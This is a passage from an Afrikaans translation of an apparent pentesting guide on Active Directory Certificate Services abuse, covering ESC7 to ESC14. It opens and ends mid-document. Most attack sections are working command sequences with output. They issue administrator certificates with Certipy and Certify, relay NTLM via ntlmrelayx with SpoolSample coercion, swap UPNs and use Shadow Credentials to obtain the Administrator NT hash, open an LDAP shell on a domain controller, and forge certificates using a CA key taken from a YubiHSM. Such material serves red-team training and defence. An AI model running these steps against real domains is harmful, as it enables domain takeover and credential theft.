[-] Failed to request certificate
```

Met ons **`Manage CA` en `Manage Certificates`** kan ons dan die **mislukte sertifikaatversoek uitreik** met die `ca`-opdrag en die `-issue-request <request ID>`-parameter.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

En laastens kan ons die **uitgereikte sertifikaat ophaal** met die `req`-opdrag en die `-retrieve <request ID>`-parameter.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Aanval 3 – Misbruik van die Manage Certificates-uitbreiding (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Verduideliking

Benewens die klassieke ESC7-misbruike (om EDITF-kenmerke te aktiveer of hangende versoeke goed te keur), het **Certify 2.0** 'n splinternuwe primitief onthul wat slegs die rol *Manage Certificates* (ook bekend as **Certificate Manager / Officer**) op die ondernemings-CA vereis.<sup>[[3]](#references)</sup>

Die `ICertAdmin::SetExtension`-RPC-metode kan deur enige prinsipaal met *Manage Certificates* uitgevoer word.  Hoewel wettige CA's die metode tradisioneel gebruik het om uitbreidings op **hangende** versoeke by te werk, kan 'n aanvaller dit misbruik om **'n *nie-verstek* -sertifikaatuitbreiding by te voeg** (byvoorbeeld 'n pasgemaakte *Certificate Issuance Policy* -OID soos `1.1.1.1`) by 'n versoek wat op goedkeuring wag.

Omdat die geteikende sjabloon **nie 'n verstekwaarde vir daardie uitbreiding definieer nie**, sal die CA NIE die aanvaller-beheerde waarde oorskryf wanneer die versoek uiteindelik uitgereik word nie.  Die gevolglike sertifikaat bevat dus 'n aanvallergekose uitbreiding wat kan:

* Voldoen aan vereistes vir toepassings- / uitreikingsbeleide van ander kwesbare sjablone (wat tot voorregte-eskalasie lei).
* Bykomende EKU's of beleide invoeg wat die sertifikaat onverwagte vertroue in derdepartystelsels verleen.

Kortom, *Manage Certificates* – wat voorheen as die “minder kragtige” helfte van ESC7 beskou is – kan nou vir volle voorregte-eskalasie of langtermynvolharding ingespan word, sonder om aan die CA-konfigurasie te raak of die meer beperkende *Manage CA* -reg te vereis.

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Misbruik van die primitief met Certify 2.0

1. **Dien 'n sertifikaatversoek in wat *hangend* sal bly.**  Dit kan afgedwing word met 'n sjabloon wat bestuurdergoedkeuring vereis:
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Voeg 'n pasgemaakte uitbreiding by die hangende versoek** met die nuwe `manage-ca`-opdrag:
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   *As die sjabloon nie reeds die *Certificate Issuance Policies* -uitbreiding definieer nie, sal die waarde hierbo ná uitreiking behoue bly.*

3. **Reik die versoek uit** (as jou rol ook goedkeuringsregte vir *Manage Certificates* het), of wag dat 'n operateur dit goedkeur.  Sodra dit uitgereik is, laai die sertifikaat af:
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Die gevolglike sertifikaat bevat nou die kwaadwillige uitreikingsbeleids-OID en kan in daaropvolgende aanvalle gebruik word (bv. ESC13, domein-eskalasie, ens.).

> LET WEL:  Dieselfde aanval kan met Certipy ≥ 4.7 uitgevoer word deur die `ca`-opdrag en die `-set-extension`-parameter.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>NTLM-aflos na AD CS HTTP-eindpunte – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Verduideliking

> [!TIP]
> In omgewings waar **AD CS geïnstalleer is**, as daar 'n **kwesbare webregistrasie-eindpunt** bestaan en minstens een **sertifikaatsjabloon gepubliseer is** wat **domeinrekenaarregistrasie en kliëntverifikasie** toelaat (soos die verstek-**`Machine`** -sjabloon), kan **enige rekenaar met die spooler-diens aktief deur 'n aanvaller gekompromitteer word**!

AD CS ondersteun verskeie **HTTP-gebaseerde inskrywingsmetodes** , wat beskikbaar gestel word deur bykomende bedienerrolle wat administrateurs kan installeer. Hierdie koppelvlakke vir HTTP-gebaseerde sertifikaatinskrywing is vatbaar vir **NTLM-aflosaanvalle**. ’n Aanvaller kan vanaf ’n **gekompromitteerde masjien enige AD-rekening naboots wat via inkomende NTLM verifieer**. Terwyl die aanvaller die slagofferrekening naboots, kan hy hierdie webkoppelvlakke gebruik om **’n kliëntverifikasi sertifikaat aan te vra met die `User`- of `Machine`-sertifikaatsjablone**.

- Die **webinskrywingskoppelvlak** (’n ouer ASP-toepassing beskikbaar by `http://<caserver>/certsrv/`), gebruik standaard slegs HTTP, wat geen beskerming teen NTLM-aflosaanvalle bied nie. Daarbenewens laat dit uitdruklik slegs NTLM-verifikasie via sy HTTP-magtigingskopskrif toe, wat veiliger verifikasiemetodes soos Kerberos onbruikbaar maak.
- Die **Certificate Enrollment Service** (CES), die **Certificate Enrollment Policy** (CEP)-webdiens en die **Network Device Enrollment Service** (NDES) ondersteun by verstek onderhandelingsverifikasie via hul HTTP-magtigingskopskrif. Onderhandelingsverifikasie **ondersteun albei** , Kerberos en **NTLM**, wat ’n aanvaller in staat stel om verifikasie tydens aflosaanvalle na **NTLM af te gradeer** . Hoewel hierdie webdienste HTTPS by verstek aktiveer, **beskerm HTTPS alleen nie teen NTLM-aflosaanvalle nie**. Beskerming teen NTLM-aflosaanvalle vir HTTPS-dienste is slegs moontlik wanneer HTTPS met kanaalbinding gekombineer word. Ongelukkig aktiveer AD CS nie Extended Protection for Authentication op IIS nie, wat vir kanaalbinding vereis word.<sup>[[6]](#references)</sup>

’n Algemene **probleem** met NTLM-aflosaanvalle is die **kort duur van NTLM-sessies** en die feit dat die aanvaller nie met dienste kan kommunikeer wat **NTLM-ondertekening vereis** nie.

Hierdie beperking kan egter oorkom word deur ’n NTLM-aflosaanval te benut om ’n sertifikaat vir die gebruiker te bekom, aangesien die geldigheidstydperk van die sertifikaat die sessie se duur bepaal, en die sertifikaat gebruik kan word met dienste wat **NTLM-ondertekening vereis**. Vir instruksies oor hoe om ’n gesteelde sertifikaat te gebruik, verwys na:


{{#ref}}
account-persistence.md
{{#endref}}

Nog ’n beperking van NTLM-aflosaanvalle is dat **’n masjien onder die aanvaller se beheer deur ’n slagofferrekening geverifieer moet word**. Die aanvaller kan óf wag óf probeer om hierdie verifikasie **af te dwing** :


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Misbruik**

[**Certify**](https://github.com/GhostPack/Certify) se `cas` lys **geaktiveerde HTTP AD CS-eindpunte** op:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

Die `msPKI-Enrollment-Servers`-eienskap word deur ondernemingssertifikaatowerhede (CA’s) gebruik om Certificate Enrollment Service (CES)-eindpunte te stoor. Hierdie eindpunte kan met die hulpmiddel **Certutil.exe** ontleed en gelys word:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Misbruik met Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Misbruik met [Certipy](https://github.com/ly4k/Certipy)

Certipy se versoek om ’n sertifikaat word by verstek op die `Machine`- of `User`-sjabloon gebaseer, na gelang daarvan of die rekeningnaam wat oorgedra word op `$` eindig. ’n Alternatiewe sjabloon kan met die `-template`-parameter gespesifiseer word.

’n Tegniek soos [PetitPotam](https://github.com/ly4k/PetitPotam) kan dan gebruik word om verifikasie af te dwing. Wanneer domeinbeheerders betrokke is, moet `-template DomainController` gespesifiseer word.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Geen sekuriteitsuitbreiding - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Verduideliking

Die **`CT_FLAG_NO_SECURITY_EXTENSION`** -waarde (`0x80000`) vir **`msPKI-Enrollment-Flag`**, bekend as ESC9, laat die `szOID_NTDS_CA_SECURITY_EXT`-SID-uitbreiding uit ’n sertifikaat weg. Ouer ESC9-voorbeelde is afhanklik van KDC-versoenbaarheidsgedrag (`StrongCertificateBindingEnforcement=1`) of ’n afsonderlike roete vir swak Schannel-kartering. Waarde `1` is ’n **historiese versoenbaarheidinstelling**, nie ’n huidige verstekwaarde nie: Microsoft sê dat die KDC-oorheersing nie meer ondersteun word sedert die Windows-sekuriteitsopdatering van 9 September 2025 nie. Gaan die teiken se werklike opdatering en verifikasie-eindpunt na voordat jy ’n ouer prosedure toepas.<sup>[[7]](#references)</sup> Sien [Microsoft se riglyne vir die ontplooiing](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Die omstandighede waaronder die instelling van hierdie vlag betekenisvol word, sluit die volgende in:

- Op ’n ouer, versoenbare KDC laat die effektiewe sertifikaatbindingbeleid die kartering toe; andersins aktiveer die Schannel-eindpunt afsonderlik UPN-kartering deur middel van `CertificateMappingMethods`-bis `0x4`.
- Die sertifikaat is gemerk met die `CT_FLAG_NO_SECURITY_EXTENSION`-vlag binne die `msPKI-Enrollment-Flag`-instelling.
- Enige kliëntverifikasie-EKU word in die sertifikaat gespesifiseer.
- `GenericWrite`-toestemmings is beskikbaar op enige rekening wat gekompromitteer moet word.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Misbruikscenario

Gestel `John@corp.local` het `GenericWrite`-toestemmings op `Jane@corp.local`, met die doel om `Administrator@corp.local` te kompromitteer. Die `ESC9`-sertifikaatsjabloon, waarvoor `Jane@corp.local` mag registreer, is opgestel met die `CT_FLAG_NO_SECURITY_EXTENSION`-vlag in sy `msPKI-Enrollment-Flag`-instelling.

Eers word `Jane` se hash met Shadow Credentials verkry, danksy `John` se `GenericWrite`:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Daarna word `Jane` se `userPrincipalName` verander na `Administrator`, met die domeingedeelte `@corp.local` doelbewus weggelaat:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Hierdie verandering oortree nie die beperkings nie, aangesien `Administrator@corp.local` steeds verskil van `Administrator` se `userPrincipalName`.

Daarna word die kwesbaar gemerkte `ESC9`-sertifikaatsjabloon deur `Jane` aangevra:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

Daar word opgemerk dat die sertifikaat se `userPrincipalName` na `Administrator` verwys, sonder enige “object SID”.

`Jane` se `userPrincipalName` word dan na haar oorspronklike waarde, `Jane@corp.local`, teruggestel:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

’n Verifikasiepoging met die uitgereikte sertifikaat lewer nou die NT-hash van `Administrator@corp.local`. Die opdrag moet `-domain <domain>` insluit omdat die sertifikaat nie ’n domein spesifiseer nie:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Swak sertifikaatkarterings – ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Verduideliking

Twee afsonderlike sertifikaatkarteringsbeleide word dikwels onder ESC10 bespreek. Lees die instelling op die eindpunt wat die betrokke verifikasie werklik hanteer:

- Schannel se `CertificateMappingMethods` onder `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` beheer TLS-kliëntsertifikaatkartering op die toepassingsbediener. Die UPN-bis is `0x4`; die verstekwaarde op opgedateerde stelsels is `0x18` (`0x8 | 0x10`).
- KDC `StrongCertificateBindingEnforcement` onder `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` het histories Kerberos-sertifikaatbindingversoenbaarheid beheer. Waarde `1` is nie ’n betroubare huidige verstekwaarde nie, en Microsoft het ondersteuning vir hierdie oorheersing met die Windows-sekuriteitsopdatering van 9 September 2025 beëindig. Die toestand daarvan beskryf nie op sigself Schannel se UPN-kartering nie.<sup>[[7]](#references)</sup>

**Geval 1**

Histories, wanneer ’n ouer KDC `StrongCertificateBindingEnforcement=0` gerespekteer het; verifieer die opdateringsvlak, aangesien die oorheersing nie meer op huidige stelsels met opdaterings ondersteun word nie.

**Geval 2**

Wanneer die Schannel-kliëntsertifikaat-eindpunt die UPN-bis (`0x4`) van `CertificateMappingMethods` geaktiveer het. Dit is ’n aparte instelling van KDC-afdwinging van sterk binding en vereis steeds ’n kliëntstawingsertifikaat waarvoor ingeskryf kan word, plus doeltreffende beheer oor die gekarteerde rekeningkenmerk.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Misbruikgeval 1

In ’n ouer ontplooiing waar die KDC steeds `StrongCertificateBindingEnforcement=0` respekteer, kan beheer oor ’n rekening se `userPrincipalName` deel vorm van ’n swak karteringspad na ’n ander rekening. Die vereiste sertifikaatinskrywing, kartering, teikenidentiteit en suksesvolle stawing moet afsonderlik nagegaan word; ’n `GenericWrite`-ACE of registerwaarde alleen bewys nie dat ’n rekening oorgeneem is nie.

Byvoorbeeld, met `GenericWrite`-toestemmings oor `Jane@corp.local` probeer ’n aanvaller `Administrator@corp.local` kompromitteer. Die prosedure weerspieël ESC9 en laat toe dat enige sertifikaatsjabloon gebruik word.

Eers word `Jane` se hash met Shadow Credentials verkry deur die `GenericWrite` uit te buit.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Daarna word `Jane` se `userPrincipalName` na `Administrator` verander, met opset sonder die `@corp.local`-deel om ’n beperkingsoortreding te vermy.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Hierna word ’n sertifikaat wat kliëntstawing moontlik maak as `Jane` aangevra, met die verstek-`User`-sjabloon.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

`Jane` se `userPrincipalName` word dan na die oorspronklike waarde, `Jane@corp.local`, teruggestel.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Stawing met die verkrygde sertifikaat lewer die NT-hash van `Administrator@corp.local` op. Die domein moet in die opdrag gespesifiseer word, aangesien die sertifikaat geen domeinbesonderhede bevat nie.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Misbruikgeval 2

Wanneer `CertificateMappingMethods` die `UPN`-bisvlag (`0x4`) bevat, kan rekening A met `GenericWrite`-toestemmings enige rekening B kompromitteer wat nie ’n `userPrincipalName`-eienskap het nie, insluitend masjienrekeninge en die ingeboude domeinadministrateur `Administrator`.

Die doel hier is om `DC$@corp.local` te kompromitteer. Dit begin met die verkryging van `Jane` se hash deur Shadow Credentials te gebruik en die `GenericWrite` uit te buit.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

`Jane` se `userPrincipalName` word dan op `DC$@corp.local` gestel.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

’n Sertifikaat vir kliëntstawing word as `Jane` aangevra met die verstek-`User`-sjabloon.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

`Jane` se `userPrincipalName` word ná hierdie proses na die oorspronklike waarde teruggestel.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Om met Schannel te staaf, word Certipy se `-ldap-shell`-opsie gebruik. Dit dui op suksesvolle stawing as `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Deur die LDAP-dop maak opdragte soos `set_rbcd` aanvalle met Hulpbron-gebaseerde Beperkte Delegering (RBCD) moontlik, wat die domeinbeheerder moontlik kan kompromitteer.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Hierdie kwesbaarheid strek ook tot enige gebruikersrekening sonder ’n `userPrincipalName`, of waar dit nie met die `sAMAccountName` ooreenstem nie. Die verstekrekening `Administrator@corp.local` is ’n vernaamste teiken vanweë sy verhoogde LDAP-regte en die feit dat dit by verstek nie ’n `userPrincipalName` het nie.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>NTLM na ICPR aflos – ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Verduideliking

As die CA-bediener nie met `IF_ENFORCEENCRYPTICERTREQUEST` opgestel is nie, kan NTLM-aflosaanvalle sonder ondertekening via die RPC-diens uitgevoer word. [Verwysing hier](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Jy kan `certipy` gebruik om vas te stel of `Enforce Encryption for Requests` gedeaktiveer is; certipy sal dan `ESC11`-kwesbaarhede wys.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Misbruikscenario

Jy moet ’n aflosbediener opstel:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Let wel: Vir domeinbeheerders moet ons `-template` in DomainController spesifiseer.

Of gebruik [sploutchy se vertakking van impacket](https://github.com/sploutchy/impacket):

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Doptoegang tot ADCS-CA met YubiHSM – ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Verduideliking

Administrateurs kan die sertifikaatowerheid opstel om die sertifikaatsleutel op ’n eksterne toestel, soos die “Yubico YubiHSM2”, te stoor.

As ’n USB-toestel via ’n USB-poort aan die CA-bediener gekoppel is, of aan ’n USB-toestelbediener indien die CA-bediener ’n virtuele masjien is, word ’n verifikasiesleutel (soms ’n “wagwoord” genoem) vereis sodat die sleutelbergingsverskaffer sleutels in die YubiHSM kan genereer en gebruik.

Hierdie sleutel/wagwoord word in die register in helder teks onder `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword` gestoor.

Verwysing [hier](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Misbruikscenario

As die CA se private sleutel op ’n fisiese USB-toestel gestoor is wanneer jy doptoegang verkry, is dit moontlik om die sleutel te herwin.

Eerstens moet jy die CA-sertifikaat verkry (dit is publiek), en dan:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Gebruik laastens die certutil-opdrag `-sign` om ’n nuwe, arbitrêre sertifikaat met die CA-sertifikaat en sy private sleutel te vervals.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Misbruik van OID-groepkoppeling – ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Verduideliking

Met die `msPKI-Certificate-Policy`-kenmerk kan die uitreikingsbeleid by die sertifikaatsjabloon gevoeg word. Die `msPKI-Enterprise-Oid`-objekte wat verantwoordelik is vir die uitreikingsbeleide, kan in die Configuration Naming Context (CN=OID,CN=Public Key Services,CN=Services) van die PKI-OID-houer gevind word. ’n Beleid kan met behulp van hierdie objek se `msDS-OIDToGroupLink`-kenmerk aan ’n AD-groep gekoppel word. Dit stel ’n stelsel in staat om ’n gebruiker wat die sertifikaat aanbied, te magtig asof hy ’n lid van die groep is. [Verwysing hier](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Met ander woorde, wanneer ’n gebruiker toestemming het om vir ’n sertifikaat in te skryf en die sertifikaat aan ’n OID-groep gekoppel is, kan die gebruiker die groep se regte erf.

Gebruik [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) om OIDToGroupLink te vind:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Misbruikscenario

Om ’n gebruiker se toestemming te vind, kan jy `certipy find` of `Certify.exe find /showAllPermissions` gebruik.

As `John` toestemming het om vir `VulnerableTemplate` in te skryf, kan die gebruiker die regte van die groep `VulnerableGroup` erf.

Al wat hy hoef te doen, is om die sjabloon te spesifiseer; dan kry hy ’n sertifikaat met OIDToGroupLink-regte.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Misbruik van eksplisiete sertifikaatkartering — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Verduideliking

Die beskrywing by https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping is besonder deeglik. Hieronder volg ’n aanhaling van die oorspronklike teks.<sup>[[14]](#references)</sup>

ESC14 handel oor kwesbaarhede wat voortspruit uit “swak eksplisiete sertifikaatkartering”, hoofsaaklik weens die misbruik of onveilige opstelling van die `altSecurityIdentities`-kenmerk op Active Directory-gebruiker- of rekenaarrekeninge. Hierdie kenmerk met veelvuldige waardes stel administrateurs in staat om X.509-sertifikate handmatig aan ’n AD-rekening te koppel vir verifikasiedoeleindes. Wanneer hierdie eksplisiete karterings ingevul is, kan hulle die versteklogika vir sertifikaatkartering oorheers. Dié logika steun gewoonlik op UPN’e of DNS-name in die sertifikaat se SAN, of op die SID wat in die `szOID_NTDS_CA_SECURITY_EXT`-sekuriteitsuitbreiding ingebed is.

’n “Swak” kartering kom voor wanneer die stringwaarde wat binne die `altSecurityIdentities`-kenmerk gebruik word om ’n sertifikaat te identifiseer, te wyd omskryf is, maklik geraai kan word, op nie-unieke sertifikaatvelde berus of maklik vervalsbare sertifikaatkomponente gebruik. As ’n aanvaller ’n sertifikaat kan bekom of opstel waarvan die kenmerke met so ’n swak omskrewe eksplisiete kartering vir ’n bevoorregte rekening ooreenstem, kan hy daardie sertifikaat gebruik om as daardie rekening te verifieer en hom voor te doen.

Voorbeelde van potensieel swak karteringstringe in `altSecurityIdentities` sluit in:

- Kartering slegs volgens ’n algemene gewone naam (CN) van die onderwerp: bv. `X509:<S>CN=SomeUser`. ’n Aanvaller kan moontlik ’n sertifikaat met hierdie CN by ’n minder veilige bron bekom.
- Die gebruik van te algemene onderskeidende name (DN’s) van die uitreiker of onderwerp, sonder verdere kwalifikasie soos ’n spesifieke reeksnommer of onderwerp-sleutelidentifiseerder: bv. `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Die gebruik van ander voorspelbare patrone of nie-kriptografiese identifiseerders waaraan ’n aanvaller moontlik kan voldoen in ’n sertifikaat wat hy wettiglik kan bekom of vervals (indien hy ’n CA gekompromitteer het of ’n kwesbare sjabloon soos in ESC1 gevind het).

Die `altSecurityIdentities`-kenmerk ondersteun verskeie formate vir kartering, soos:

- `X509:<I>IssuerDN<S>SubjectDN` (karteer volgens die volledige DN van die uitreiker en onderwerp)
- `X509:<SKI>SubjectKeyIdentifier` (karteer volgens die waarde van die sertifikaat se onderwerp-sleutelidentifiseerder-uitbreiding)
- `X509:<SR>SerialNumberBackedByIssuerDN` (karteer volgens reeksnommer, implisiet gekwalifiseer deur die uitreiker se DN) - dit is nie ’n standaardformaat nie; gewoonlik is dit `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (karteer volgens ’n RFC822-naam, gewoonlik ’n e-posadres, uit die SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (karteer volgens ’n SHA1-hutswaarde van die sertifikaat se rou publieke sleutel - oor die algemeen sterk)

Die sekuriteit van hierdie karterings hang af van die identifiseerders in die kartering. Microsoft klassifiseer karterings op grond van e-pos- of onderwerpsname, insluitend `X509:<RFC822>`, as **swak**. In Volle Afdwingingsmodus word ’n sertifikaat sonder ’n sterk kartering afgekeur; die Windows-sekuriteitsopdatering van September 2025 het die opsie verwyder om na Verenigbaarheidsmodus terug te keer. ’n Swak kartering alleen is dus nie ’n betroubare huidige manier om iemand na te boots nie. Gaan die domeinbeheerder se werklike pleistervlak en sertifikaatkarteringsgedrag na voordat ’n swak-karteringscenario beoordeel word. Skryftoegang tot `altSecurityIdentities` is ’n afsonderlike leidraad: ’n aanvaller met ’n toepaslike vertroude sertifikaat kan moontlik ’n **sterk** eksplisiete kartering byvoeg, onderhewig aan die effektiewe toestemmings en sertifikaatvalidering. Sien [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) en [die ESC14-navorsing](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Mislukkings met sertifikaatstawing moet ook gediagnoseer word: ’n gedeaktiveerde teikenrekening of ’n wagwoord wat verval het, kan aanmelding verhoed, selfs wanneer die sertifikaat self steeds geldig is.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Misbruikscenario

ESC14 teiken **eksplisiete sertifikaatkarterings** in Active Directory (AD), spesifiek die `altSecurityIdentities`-kenmerk. As hierdie kenmerk gestel is (deur ontwerp of weens ’n verkeerde konfigurasie), kan aanvallers rekeninge naboots deur sertifikate aan te bied wat met die kartering ooreenstem.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Scenario A: Aanvaller kan na `altSecurityIdentities` skryf

